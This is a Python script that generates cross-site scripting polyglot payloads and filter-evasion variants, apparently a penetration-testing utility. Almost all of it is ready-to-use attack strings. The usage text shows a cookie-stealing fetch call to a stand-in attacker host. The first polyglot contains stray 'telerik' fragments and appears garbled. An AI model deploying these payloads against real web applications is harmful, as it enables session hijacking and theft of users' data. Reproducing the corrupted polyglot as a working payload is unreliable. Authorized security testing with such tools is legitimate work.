#!/usr/bin/env python3
"""
XSS Polyglot Payload Generator

Description:
    Generates polyglot XSS payloads that work across multiple injection
    contexts (HTML tag, attribute, script, URL). Includes WAF bypass
    variants using various encoding and obfuscation techniques.

Usage:
    python xss-polyglot-generator.py
    python xss-polyglot-generator.py --waf-bypass --output polyglots.txt
    python xss-polyglot-generator.py --custom-func "fetch('https://evil.com/?c='+document.cookie)"

Related KB Article:
    webapp-kb/07-injection/xss-polyglots.md
"""

import argparse
import base64
import sys
import urllib.parse

# Classic polyglots that work in multiple contexts
POLYGLOTS = [
    # Breaks out of: script strings, HTML attributes, tags
    "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert() )//%%0telerik%%0D0telerik%%0A/telerik/<</telerik/stYle/telerik/telerik</telerik/titLe/telerik/telerik</telerik/teXtarEa/telerik/</telerik/xss>&telerik={oNcliCk:alert()}//",
    # Short multi-context polyglot
    "'-alert(1)-'",
    '"><img src=x onerror=alert(1)>//',
    # Script + attribute + tag breakout
    "\"'><script>alert(1)</script>",
    # SVG-based polyglot
    "<svg/onload=alert(1)//",
    # IMG with multiple event handlers
    "<img src=x onerror=alert(1) onload=alert(2)>",
    # Compact polyglot covering many contexts
    "javascript:/*--></title></style></textarea></script></xmp>"
    "<svg/onload='+/\"/+/onmouseover=1/+/[*/[]/+alert(1)//'>",
    # Breaking template literals, strings, and tags
    "${alert(1)}\"'><svg/onload=alert(1)>",
    # Double encoding context escape
    "%22%3E%3Cscript%3Ealert(1)%3C/script%3E",
    # Event handler polyglot
    "' onfocus='alert(1)' autofocus='",
]

# WAF bypass techniques
WAF_BYPASSES = {
    "unicode_escapes": [
        "<script>\\u0061lert(1)</script>",
        "<script>\\u{61}lert(1)</script>",
        "<img src=x onerror=\\u0061lert(1)>",
    ],
    "constructor_trick": [
        "<img src=x onerror=this.constructor.constructor('alert(1)')()>",
        "<svg/onload=self['al'+'ert'](1)>",
        "<img src=x onerror=window['al\\x65rt'](1)>",
    ],
    "encoding_bypass": [
        "<script>eval(atob('YWxlcnQoMSk='))</script>",
        "<img src=x onerror=eval(String.fromCharCode(97,108,101,114,116,40,49,41))>",
    ],
    "tag_mutation": [
        "<sVg/OnLoAd=alert(1)>",
        "<ScRiPt>alert(1)</sCrIpT>",
        "<BODY ONLOAD=alert(1)>",
        "<iMg sRc=x oNeRrOr=alert(1)>",
    ],
    "comment_bypass": [
        "<script>al/**/ert(1)</script>",
        "<img src=x onerror='al\x65rt(1)'>",
    ],
    "protocol_bypass": [
        "javascript\x09:alert(1)",
        "javascript\x0a:alert(1)",
        "javascript\x0d:alert(1)",
        "\x6Aavascript:alert(1)",
    ],
    "svg_tricks": [
        "<svg><animate onbegin=alert(1) attributeName=x dur=1s>",
        "<svg><set onbegin=alert(1) attributeName=x to=1>",
        "<svg><desc><![CDATA[</desc><script>alert(1)</script>]]></svg>",
    ],
    "dom_clobbering": [
        "<form id=x tabindex=1 onfocus=alert(1)><input autofocus>",
        "<details open ontoggle=alert(1)><summary>click</summary>",
        "<marquee onstart=alert(1)>xss</marquee>",
    ],
}


def generate_custom_payload(func_body):
    """Replace alert(1) with a custom JS function in all polyglots.

    Args:
        func_body: JavaScript code to execute instead of alert(1)

    Returns:
        List of polyglots with custom function
    """
    results = []
    for p in POLYGLOTS:
        results.append(p.replace("alert(1)", func_body).replace("alert()", func_body))
    return results


def url_encode_payload(payload):
    """URL-encode a payload for query string injection."""
    return urllib.parse.quote(payload, safe="")


def html_char_encode(payload):
    """HTML character reference encode for filter bypass."""
    return "".join("&#%d;" % ord(c) for c in payload)


def main():
    parser = argparse.ArgumentParser(
        description="XSS Polyglot Payload Generator"
    )
    parser.add_argument("--waf-bypass", action="store_true",
                        help="Include WAF bypass payload variants")
    parser.add_argument("--custom-func", default=None,
                        help="Custom JS function body to replace alert(1)")
    parser.add_argument("--url-encode", action="store_true",
                        help="Also output URL-encoded versions")
    parser.add_argument("-o", "--output", default=None,
                        help="Output file (default: stdout)")

    args = parser.parse_args()
    output = open(args.output, "w") if args.output else sys.stdout

    try:
        # Standard polyglots
        payloads = list(POLYGLOTS)
        if args.custom_func:
            payloads = generate_custom_payload(args.custom_func)

        output.write("# === POLYGLOT PAYLOADS ===\n")
        for p in payloads:
            output.write("%s\n" % p)
            if args.url_encode:
                output.write("  [urlenc] %s\n" % url_encode_payload(p))

        # WAF bypass variants
        if args.waf_bypass:
            for category, bypass_list in WAF_BYPASSES.items():
                output.write("\n# === WAF BYPASS: %s ===\n" % category.upper())
                for bp in bypass_list:
                    if args.custom_func:
                        bp = bp.replace("alert(1)", args.custom_func)
                    output.write("%s\n" % bp)
                    if args.url_encode:
                        output.write("  [urlenc] %s\n" % url_encode_payload(bp))

        total = len(payloads)
        if args.waf_bypass:
            total += sum(len(v) for v in WAF_BYPASSES.values())
        print("[+] Generated %d payloads" % total, file=sys.stderr)

    finally:
        if args.output:
            output.close()


if __name__ == "__main__":
    main()
